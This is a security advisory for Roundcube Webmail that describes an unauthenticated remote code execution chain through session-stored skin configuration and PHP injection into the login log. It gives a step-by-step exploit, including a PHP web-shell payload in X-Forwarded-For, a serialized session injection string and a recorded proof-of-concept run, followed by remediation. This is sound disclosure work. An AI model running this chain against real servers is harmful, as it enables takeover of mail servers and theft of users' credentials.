# Roundcube Webmail: unauthenticated remote code execution via session-stored skin configuration and PHP log injection

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Affected components:**
* `program/include/rcmail_output_json.php` — every key of `$_SESSION['skin_config']` is promoted to global configuration without an allow-list
* `program/lib/Roundcube/rcube_utils.php` — `remote_ip()` returns `X-Forwarded-For` / `X-Real-IP` verbatim
* `program/include/rcmail.php` — `log_login()` writes that value into a log line on a failed, unauthenticated login
* `program/lib/Roundcube/rcube.php` — `write_log()` reads `log_dir` and `log_file_ext` at write time and appends the line to the file
**Vulnerability class:** CWE-94 / CWE-15 / CWE-117
**CVSS 3.1:** **8.1 High** — `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`

---

## 1. Vulnerability principle

Three code defects combine.

1. The JSON output class copies **arbitrary keys** from `$_SESSION['skin_config']` into the application's configuration object. `skin_config` is a legitimate session value (the active skin writes it), but nothing restricts which keys it may contain.
2. `rcube_utils::remote_ip()` concatenates the raw `X-Forwarded-For` and `X-Real-IP` request headers into a display string, with no character filtering and no length limit.
3. On a failed login — which requires no credentials — `log_login()` writes that string into a log line, and `rcube::write_log()` reads `log_dir` and `log_file_ext` from the configuration **at the moment of the write**.

Because of (1), the attacker does not need to control `log_dir`. Setting only two keys is enough:

```
log_file_ext = ".php"
log_logins   = true
```

The log file the application was already going to write becomes `<log_dir>/userlogins.php`. `<log_dir>` is the deployment's own `logs/` directory — the directory upstream's `INSTALL` requires the webserver to write to, and which in the 1.6.x layout sits inside the document root. The attacker-supplied `X-Forwarded-For` header, by then inside that file, is executed as PHP when the file is requested.

The chain requires no account, no login, no plugin, no gadget and no attacker-chosen directory. The only substantive precondition is a writable, attacker-reachable session backend (see §5).

## 2. Impact

Arbitrary command execution as the webserver user, from unauthenticated HTTP requests. The demonstrated proof is `?0=id` returning `uid=33(www-data)`, and a second, unrelated command (`uname -a`) returning the kernel string.

From there: read `config/config.inc.php` (database credentials and the `des_key` used to encrypt stored mailbox passwords), read the database, read the mail store, modify application files, and pivot to anything else running as that user. Roundcube is the component that holds users' IMAP credentials.

## 3. Affected versions

| Version | Status |
|---|---|
| 1.6.17 | vulnerable — identical code blocks; `logs/` is inside the document root in the 1.6.x layout |
| 1.6.19 | vulnerable — verified end to end (reference target) |
| 1.7.4 | vulnerable — code byte-identical; exploitation additionally requires a web-writable, PHP-executed directory under `public_html/` (see §5) |
| `master` (`1468016e4`, 2026-10-11) | vulnerable — code byte-identical |

Verified by content hash of `rcmail_output_json.php`, `rcmail.php`, `rcube.php` and `rcube_utils.php` across the four trees. The only behavioural difference is the JSON-selection channel (`_remote=1` in 1.6.x, the `X-Roundcube-Request` header in 1.7.x), which is a request-shape detail, not a fix. No upstream patch exists in any examined version.

Releases earlier than 1.6.17 were not inspected and are not claimed.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H   ->  8.1  High
```

* `AV:N` — two HTTP requests from anywhere.
* `AC:H` — the attacker must be able to write to the deployment's session backend (memcache/memcached/redis) and reach it. That is a condition the attacker does not fully control; this is why `AC:H` is used rather than `AC:L`. Once it is met, the exploit is deterministic.
* `PR:N` — no account of any kind. The session used is the anonymous session any visitor receives from `GET /`.
* `UI:N` — no user interaction; the attacker supplies the "failed login" themselves.
* `S:U` — code runs as the webmail application's own user; its authority is not exceeded.
* `C:H/I:H/A:H` — arbitrary command execution as the user that reads the configuration, database and mail store.

Severity is **High**, not Critical: the shipped default `session_storage = 'db'` is not affected, and the 1.7.x layout is not exploitable without an additional deployment property. A reviewer who considers the session-backend condition fully attacker-controlled might use `AC:L` (9.8), but that assumes away the deployment prerequisite; 8.1 is the conservative, precondition-aware score used here.

## 5. Preconditions

| # | Condition | Default | Note |
|---|---|---|---|
| P1 | `session_storage` ∈ {`memcache`, `memcached`, `redis`} **and** the backend is reachable and writable by the attacker | `db` | the single substantive precondition; the shipped default does not satisfy it |
| P2 | a directory writable by the webserver and executed as PHP, inside the document root | satisfied by the 1.6.x layout (`INSTALL` puts `logs/` there and requires it writable); **not** by 1.7.x | on 1.7.x this is an additional deployment property; `public_html/` was measured as not writable in the shipped tree |
| P3 | `log_logins` | `false` | set to `true` by the attacker via P1 input |
| P4 | `log_file_ext` | `.log` | set to `.php` by the attacker via P1 input |
| P5 | anything else | — | none: no account, no victim, no plugin, no proxy configuration |

On P2 for 1.6.x: `INSTALL:39` instructs the administrator to place the folder inside the document root, and `INSTALL:52-55` requires `logs/` and `temp/` to be writable by the webserver. The only protection is `.htaccess` (`Require all denied`), which is honoured only when `AllowOverride` permits it; upstream's own `INSTALL:192-196` notes that Apache 2.4 disables `.htaccess` by default. For nginx, upstream ships no rules at all and tells the administrator to add them (`INSTALL:198-199`).

## 6. Exploitation steps

1. **Bootstrap an anonymous session.** `GET /` returns `Set-Cookie: roundcube_sessid=<id>` and the login form contains the request token. No credentials are used.
2. **Write the session backend** (P1). Append one entry to the stored session string and write it back:

   ```
   skin_config|a:2:{s:12:"log_file_ext";s:4:".php";s:10:"log_logins";b:1;}
   ```

   `skin_config` is not an invented construct: a normal anonymous session already contains a seven-key `skin_config` (the application writes it). The appended duplicate wins when the session string is decoded. No directory is chosen by the attacker.
3. **Trigger one unauthenticated failed login**, selecting the JSON output:

   ```
   POST / HTTP/1.1
   Cookie: roundcube_sessid=<id>
   X-Forwarded-For: <?php system($_GET[0]); ?>

   _task=login&_action=login&_token=<token>&_user=alice&_pass=x&_remote=1
   ```

   At startup the JSON output class applies the override (`log_logins=true`, `log_file_ext=.php`). The login fails and `log_login()` appends the `X-Forwarded-For` value to `<log_dir>/userlogins.php`.
4. **Request the file:** `GET /logs/userlogins.php?0=id`. The webserver executes the PHP and returns the command output. Persistence lasts until the log is rotated or removed.

On 1.7.4 the only change is the JSON selector in step 3: `X-Roundcube-Request: 1` instead of `_remote=1`.

## 7. SINK code

SINK 1 — session data becomes configuration (`program/include/rcmail_output_json.php:46-53`, 1.6.19; `:42-49`, 1.7.4):

```php
public function __construct()
{
    parent::__construct();

    if (!empty($_SESSION['skin_config'])) {
        foreach ($_SESSION['skin_config'] as $key => $value) {
            $this->config->set($key, $value, true);          // any key, any value
        }

        $value = array_merge((array) $this->config->get('dont_override'), array_keys($_SESSION['skin_config']));
        $this->config->set('dont_override', $value, true);
    }
}
```

This runs from `rcmail::startup()`, before action dispatch, so the override is in force for the whole request including the failed-login logging.

SINK 2 — unfiltered header (`program/lib/Roundcube/rcube_utils.php:1041-1060`, 1.6.19; `:1054-1078`, 1.7.4):

```php
if (!empty($_SERVER['HTTP_X_REAL_IP']) && $_SERVER['HTTP_X_REAL_IP'] != $address) {
    $remote_ip[] = 'X-Real-IP: ' . $_SERVER['HTTP_X_REAL_IP'];              // verbatim
}

if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $remote_ip[] = 'X-Forwarded-For: ' . $_SERVER['HTTP_X_FORWARDED_FOR'];  // verbatim
}

if (!empty($remote_ip)) {
    $address .= ' (' . implode(',', $remote_ip) . ')';
}
```

`log_login()` truncates the `_user` value in the same `sprintf()` (`rcmail.php:1518-1554` / `:1502-1537`) but not `remote_ip()`. The `_user` field itself is not an alternative entry point: it passes through `rcube_utils::parse_input_value()`, which calls `strip_tags()` and removes `<?php`.

SINK 3 — the log path is read at write time (`program/lib/Roundcube/rcube.php:1366,1375,1381`, 1.6.19; `:1372,1381,1386`, 1.7.4):

```php
$log_dir = self::$instance->config->get('log_dir');                 // read live
...
$name .= self::$instance->config->get('log_file_ext', '.log');      // read live
...
return file_put_contents("$log_dir/$name", $line, \FILE_APPEND) !== false;
```

## 8. SOURCE code

```php
// index.php:110  (1.6.19, document root) / public_html/index.php:110  (1.7.4)
'user'  => trim(rcube_utils::get_input_string('_user', rcube_utils::INPUT_POST)),

// index.php:181  (1.6.19) / public_html/index.php:179  (1.7.4)  -- failed-login branch
$RCMAIL->log_login($auth['user'], true, $error_code);
```

```php
// program/lib/Roundcube/rcube_utils.php:1051-1053   (1.6.19)  -- actual payload carrier
if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $remote_ip[] = 'X-Forwarded-For: ' . $_SERVER['HTTP_X_FORWARDED_FOR'];
}
```

The `_user` value is what makes the unauthenticated request reach the logging sink; the `X-Forwarded-For` header is the content that lands in the file; the session-backend write is the third external input.

The JSON output is selected by `_remote` in 1.6.x (`rcmail.php:149-150`) and by the `X-Roundcube-Request` header in 1.7.x (`rcmail.php:144`).

## 9. Call stack

```
GET /                                          (anonymous; no credentials)
  rcmail::startup()
    rcmail::json_init()                                      rcmail.php:635
      rcmail_output_json::__construct()   1.6.19 :46-53 / 1.7.4 :42-49     <-- SINK 1
        config->set('log_logins',   true,   true)
        config->set('log_file_ext', '.php', true)

POST /  _task=login&_action=login&_user=alice&_pass=x&_remote=1
        X-Forwarded-For: <?php system($_GET[0]); ?>
  (login fails)
  index.php:110 / public_html/index.php:110              <-- SOURCE
  index.php:181 / public_html/index.php:179   log_login($auth['user'], true, $error_code)
    rcmail::log_login()                  1.6.19 :1518-1554 / 1.7.4 :1502-1537
      config->get('log_logins') -> true                       (from SINK 1)
      sprintf('... from %s ...', rcube_utils::remote_ip(), ...)
        rcube_utils::remote_ip()         1.6.19 :1041-1060 / 1.7.4 :1054-1078   <-- SINK 2
      rcmail::write_log('userlogins', $message)
        rcube::write_log()
          $log_dir = config->get('log_dir')                   (deployment's own)
          $name   .= config->get('log_file_ext') -> ".php"    (from SINK 1)
          file_put_contents("$log_dir/$name", $line, FILE_APPEND)   <-- SINK 3

GET /logs/userlogins.php?0=id
  (the webserver executes the file as PHP; the injected fragment runs as the webserver user)
```

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Standalone, standard library only. It:

* asserts the target's identity by comparing content hashes of the deployed files against a pristine 1.6.19 release tree **inside the container**, and refuses to continue on mismatch;
* reads `session_storage`, `log_dir`, `log_file_ext` and `log_logins` from the deployment's own configuration, so the stock defaults are shown rather than assumed;
* bootstraps an anonymous session, reads the session from the configured backend, appends the two-key `skin_config`, triggers one failed login, and executes `id`;
* runs three controls: no session write (C1), `AllowOverride All` so the shipped `.htaccess` applies (C2), and the shipped default `db` session storage (C3).

```bash
python3 poc.py                    # identity gate + main leg + controls
python3 poc.py --legs main        # just the attack
python3 poc.py --help
```

The reference environment is a stock Roundcube 1.6.19 on Apache 2.4 + mod_php whose virtual hosts are not published to the host, so the script drives the target through `docker exec` (curl inside the container), which also provides raw TCP access to the session backend. Everything else — session bootstrap, PHP serialization, payload construction, the memcached protocol and all assertions — is in the script.

Recorded run (2026-10-17):

```
[*] identity asserted (content hash == official 1.6.19 release)
[0] preconditions (read from the deployment itself)
    version (bootstrap.php)  = 1.6.19
    session_storage = 'memcached'
    log_dir = '/srv/rc/logs/'
    log_file_ext = NULL
    log_logins = NULL
    -> log_file_ext / log_logins unset = the stock defaults ('.log' and false)
[1] bootstrap an anonymous session
    GET / -> HTTP 200  cookie=roundcube_sessid session=3n7hda88218ibkh9napv2i19qo
[2] read the session from the configured backend (memcached)
    -> session already contains a 7-key skin_config (the application writes it)
[3] ATTACK: append to skin_config (two keys; no directory chosen)
    skin_config|a:2:{s:12:"log_file_ext";s:4:".php";s:10:"log_logins";b:1;}
[4] one unauthenticated failed login, payload in X-Forwarded-For
    POST / (_task=login&_action=login&_user=alice&_remote=1) -> HTTP 200
[5] /srv/rc/logs/userlogins.php  -> created, owner www-data
[6] GET /logs/userlogins.php?0=id -> HTTP 200
      [16-Oct-2026 20:37:03 +0000]: <3n7hda88> Failed login for alice from
      127.0.0.1 (X-Forwarded-For: uid=33(www-data) gid=33(www-data)
      groups=33(www-data)
      ) in session 3n7hda88218ibkh9 (error: 0)
    --> arbitrary command execution as the webserver user : True
[6b] GET /logs/userlogins.php?0=uname -a -> HTTP 200
      ... (X-Forwarded-For: Linux 5f8cd24ad7a1 6.10.14-linuxkit ...
      aarch64 GNU/Linux
[7] CONTROLS
    C1 no session write                     -> file written=False  HTTP 404
    C2 AllowOverride All (shipped .htaccess) -> file written=True  HTTP 403
    C3 shipped default `db` session storage  -> file written=False  HTTP 404

RESULT: VULNERABLE -- unauthenticated arbitrary code execution as www-data
```

The controls establish that the file is caused by this chain: without the session write, or with the shipped `db` backend, nothing is written; with `AllowOverride All` the file is written but denied by the shipped `.htaccess`, isolating the remaining mitigation to a web-server directive. The two different commands (`id`, `uname -a`) returning different output show a working command channel, not a fixed string.

## 11. Remediation

1. **Do not promote session data to configuration.** `rcmail_output_json::__construct()` must not call `config->set()` for arbitrary keys from `$_SESSION['skin_config']`. Apply an allow-list of skin-presentation keys (the set the application itself writes), or drop the promotion and read the needed values directly from the session array. This is the root-cause fix and closes the chain by itself.
2. **Sanitise log fields.** `rcube_utils::remote_ip()` must not return attacker-controlled bytes: parse proxy headers as comma-separated IP lists and drop anything that is not an address, or apply at least the treatment `log_login()` already applies to `$user` (`strip_tags()` plus a length cap).
3. **Do not let the log destination be session-configurable.** Add a guard in `rcube::write_log()` refusing a `log_dir` inside the document root, or an extension whitelist, so this class cannot reappear.
4. **Ship server protections for `logs/`, `temp/`, `config/`, `bin/`, `SQL/`, `installer/`.** Upstream ships `.htaccess` only, which Apache 2.4 ignores by default and nginx does not read at all. Include an nginx snippet and make "these directories are not reachable over HTTP" an explicit installation/upgrade step.
5. **Operations.** Do not expose the session backend (memcached/redis) to untrusted networks; bind it to loopback or require authentication. This removes precondition P1 and therefore the chain.

## 12. Honest boundaries

* The shipped default `session_storage = 'db'` is **not** affected — measured (C3: HTTP 404), not assumed.
* `public_html/` was measured as not writable by the webserver user on the 1.7.x tree, so the shipped 1.7.x layout is not exploitable by this chain. The 1.7.x variant needs an additional web-writable, PHP-executed directory under `public_html/`; that deployment property was not surveyed or quantified.
* Earlier 1.6.x releases (before 1.6.17) were not tested; the version claim covers 1.6.17, 1.6.19, 1.7.4 and `master`, based on content-hash comparison of four files.
* The `.htaccess` mitigation is a web-server setting, not code: C2 shows the identical attack succeeding at the filesystem level and being denied only at the HTTP level.
* The date shown inside the log line is the container's UTC clock and reads one day earlier than the host clock on the day of the run.
